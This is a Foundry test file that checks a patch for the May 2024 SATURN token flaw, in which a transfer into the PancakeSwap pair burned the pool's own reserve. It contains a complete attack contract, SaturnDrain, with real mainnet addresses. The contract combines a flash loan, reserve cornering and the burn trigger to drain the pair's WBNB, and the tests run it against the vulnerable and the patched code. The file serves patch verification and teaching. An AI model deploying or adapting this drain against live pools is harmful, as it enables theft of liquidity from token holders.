// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the SATURN (May 2024) "AutoNukeLP" pool-reserve burn.
//
// The fix (patch/fix.diff): Saturn._transfer() no longer runs the sell-side burn branch,
// so a transfer into the pair never calls autoLiquidityPairTokens(), which burned SATURN
// out of the pair's own balance and then called pair.sync(). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/contracts/Saturn.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-05-SATURN_exp --match-path test/SATURN_patch.sol -vv

interface ISaturnLike {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function setEnableSwitch(bool) external;
    function enableSwitch() external view returns (bool);
}

interface IPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface IRouterLike {
    function getAmountsIn(uint256 amountOut, address[] calldata path) external view returns (uint256[] memory amounts);
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory amounts);
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IV3PoolLike {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

address constant SATURN_CREATER = 0xc8Ce1ecDfb7be4c5a661DEb6C1664Ab98df3Cd62;
address constant HOLDER_OF_TOKEN = 0xfcECDBC62DEe7233E1c831D06653b5bEa7845FcC;
ISaturnLike constant SATURN = ISaturnLike(0x9BDF251435cBC6774c7796632e9C80B233055b93);
ISaturnLike constant WBNB = ISaturnLike(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IPairLike constant PAIR = IPairLike(0x49BA6c20D3e95374fc1b19D537884b5595AA6124);
IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IV3PoolLike constant V3_POOL = IV3PoolLike(0x36696169C63e42cd08ce11f5deeBbCeBae652050);

/// The DeFiHackLabs attack from test/SATURN_exp.sol (testExploit's flash loan + the
/// pancakeV3FlashCallback body), moved into its own contract so it can run against both
/// versions. Same steps and constants as the Playground's exploit contract.
contract SaturnDrain {
    uint256 internal constant flashAmt = 3300 ether;
    uint256 internal constant finalSaturnSellAmt = 228_832_951_945_080_091_523_153;

    function run() external {
        SATURN.approve(address(ROUTER), type(uint256).max);
        WBNB.approve(address(ROUTER), type(uint256).max);
        V3_POOL.flash(address(this), 0, flashAmt, bytes(""));
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes calldata) external {
        (, bytes memory result) = address(SATURN).call(abi.encodeWithSignature("everyTimeSellLimitAmount()"));
        uint256 limit = abi.decode(result, (uint256));
        uint256 amount = SATURN.balanceOf(address(PAIR));
        address[] memory buyPath = _path(address(WBNB), address(SATURN));
        address[] memory sellPath = _path(address(SATURN), address(WBNB));

        // Corner the pool's SATURN reserve down to the per-tx sell limit.
        uint256[] memory amounts = ROUTER.getAmountsIn(amount - limit, buyPath);
        ROUTER.swapExactTokensForTokens(amounts[0], 0, buyPath, SATURN_CREATER, type(uint256).max);

        // The trigger: a transfer into the pair (the vulnerable token burns the pair's reserve here).
        SATURN.transfer(address(PAIR), finalSaturnSellAmt);

        // Sell the deposited SATURN against whatever reserve the pair now records.
        (uint256 saturnReserve,,) = PAIR.getReserves();
        amount = SATURN.balanceOf(address(PAIR));
        amounts = ROUTER.getAmountsOut(amount - saturnReserve, sellPath);
        PAIR.swap(0, amounts[1], address(this), bytes(""));

        WBNB.transfer(address(V3_POOL), flashAmt + fee1);
    }

    function _path(address a, address b) internal pure returns (address[] memory p) {
        p = new address[](2);
        p[0] = a;
        p[1] = b;
    }
}

contract SaturnPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x9bdf251435cbc6774c7796632e9c80b233055b93.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 38_488_209 - 1);
        vm.label(address(SATURN), "SATURN");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(PAIR), "pair_WBNB_SATURN");
        vm.label(address(ROUTER), "PancakeSwap Router");
        vm.label(address(V3_POOL), "pancakeV3Pool");
    }

    function _applyPatch() internal {
        vm.etch(address(SATURN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same pre-attack setup as testExploit: the owner turns enableSwitch off, the historical
    /// holder moves its SATURN to the attacker, the owner turns enableSwitch back on.
    function _newSeededAttacker() internal returns (SaturnDrain attacker) {
        attacker = new SaturnDrain{salt: bytes32(uint256(0x5a7))}();
        vm.prank(SATURN_CREATER);
        SATURN.setEnableSwitch(false);
        uint256 seed = SATURN.balanceOf(HOLDER_OF_TOKEN);
        vm.prank(HOLDER_OF_TOKEN);
        SATURN.transfer(address(attacker), seed);
        vm.prank(SATURN_CREATER);
        SATURN.setEnableSwitch(true);
        assertTrue(SATURN.enableSwitch(), "burn path live, as at the fork block");
    }

    /// Control: the unpatched Saturn lets the attack drain the pair (same attack, same fork block).
    function test_vulnerable_exploitDrainsPair() public {
        SaturnDrain attacker = _newSeededAttacker();
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        attacker.run();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        assertGt(profit, 14 ether, "vulnerable Saturn lets the attacker take ~14.17 WBNB");
        assertLt(WBNB.balanceOf(address(PAIR)), 1e15, "pair's WBNB side drained");
    }

    /// The patched Saturn: the transfer into the pair burns nothing, so the final sell returns
    /// far less WBNB than the flash loan needs; the whole transaction reverts and the pair keeps
    /// its liquidity.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        SaturnDrain attacker = _newSeededAttacker();
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        uint256 pairSaturnBefore = SATURN.balanceOf(address(PAIR));
        (uint112 r0Before, uint112 r1Before,) = PAIR.getReserves();
        uint256 supplyBefore = SATURN.totalSupply();
        uint256 attackerSaturnBefore = SATURN.balanceOf(address(attacker));

        // WBNB.transfer of the repayment fails on insufficient balance (WBNB reverts without data).
        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("patched: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gains no WBNB");
        assertEq(WBNB.balanceOf(address(PAIR)), pairWbnbBefore, "pair keeps its WBNB");
        assertEq(SATURN.balanceOf(address(PAIR)), pairSaturnBefore, "pair keeps its SATURN");
        (uint112 r0After, uint112 r1After,) = PAIR.getReserves();
        assertEq(r0After, r0Before, "SATURN reserve unchanged");
        assertEq(r1After, r1Before, "WBNB reserve unchanged");
        assertEq(SATURN.totalSupply(), supplyBefore, "nothing burned");
        assertEq(SATURN.balanceOf(address(attacker)), attackerSaturnBefore, "attacker keeps only its seed");
    }

    /// The patch keeps trading working: an ordinary sell through the router pays the 5% sell
    /// tax and returns WBNB, and it no longer burns SATURN out of the pair (total supply is
    /// unchanged and the pair's SATURN grows by at least the seller's net deposit).
    function test_patched_sellStillWorksWithoutPoolBurn() public {
        _applyPatch();
        address user = makeAddr("user");
        uint256 sellAmount = 10_000 ether;
        vm.prank(HOLDER_OF_TOKEN);
        SATURN.transfer(user, sellAmount);
        assertEq(SATURN.balanceOf(user), sellAmount, "plain wallet transfer, no tax");

        uint256 supplyBefore = SATURN.totalSupply();
        uint256 pairSaturnBefore = SATURN.balanceOf(address(PAIR));
        address[] memory path = new address[](2);
        path[0] = address(SATURN);
        path[1] = address(WBNB);

        vm.startPrank(user);
        SATURN.approve(address(ROUTER), sellAmount);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(sellAmount, 0, path, user, block.timestamp);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: user WBNB from 10,000 SATURN sell", WBNB.balanceOf(user), 18);
        emit log_named_decimal_uint(
            "patched: pair SATURN change", SATURN.balanceOf(address(PAIR)) - pairSaturnBefore, 18
        );
        assertEq(SATURN.balanceOf(user), 0, "seller's SATURN went in");
        assertGt(WBNB.balanceOf(user), 0, "seller received WBNB");
        assertEq(SATURN.totalSupply(), supplyBefore, "no SATURN burned from the pair");
        assertGe(SATURN.balanceOf(address(PAIR)), pairSaturnBefore + (sellAmount * 95) / 100, "pair got the net sell");
    }

    /// Control for the functionality test: on the original code the same sell burns SATURN out
    /// of the pair (total supply drops).
    function test_vulnerable_sellBurnsFromPair() public {
        address user = makeAddr("user");
        uint256 sellAmount = 10_000 ether;
        vm.prank(HOLDER_OF_TOKEN);
        SATURN.transfer(user, sellAmount);
        uint256 supplyBefore = SATURN.totalSupply();
        address[] memory path = new address[](2);
        path[0] = address(SATURN);
        path[1] = address(WBNB);
        vm.startPrank(user);
        SATURN.approve(address(ROUTER), sellAmount);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(sellAmount, 0, path, user, block.timestamp);
        vm.stopPrank();
        emit log_named_decimal_uint("vulnerable: SATURN burned out of the pair", supplyBefore - SATURN.totalSupply(), 18);
        assertLt(SATURN.totalSupply(), supplyBefore, "vulnerable sell burns pool SATURN");
    }
}
